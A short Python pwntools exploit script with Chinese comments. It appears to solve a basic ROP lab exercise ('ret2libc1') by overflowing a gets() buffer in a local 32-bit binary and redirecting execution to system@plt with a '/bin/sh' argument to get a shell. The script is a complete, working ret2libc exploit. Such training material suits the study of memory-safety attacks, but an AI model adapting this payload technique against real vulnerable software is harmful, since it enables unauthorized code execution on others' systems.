#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc1  (实验 2A 基础 ROP 第 4 题)

防护: NX enabled, 无 canary, 无 PIE。
漏洞: main() 中 gets() 栈溢出。
利用: 程序里有 system@plt, 且数据段正好有 "/bin/sh" 字符串。
      覆盖返回地址为 system@plt, 并为其构造 cdecl 栈帧 system("/bin/sh")。

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 自动化验证
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

system_plt = 0x08048460     # system 的 PLT 表项
binsh_addr = 0x08048720     # 程序内 "/bin/sh" 字符串
offset     = 0x6c + 4       # 112

sh = process('./ret2libc1')
# system("/bin/sh"): [返回地址=system_plt][占位返回地址][参数="/bin/sh"]
payload = flat([b'A' * offset, system_plt, b'B' * 4, binsh_addr])
sh.sendline(payload)

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
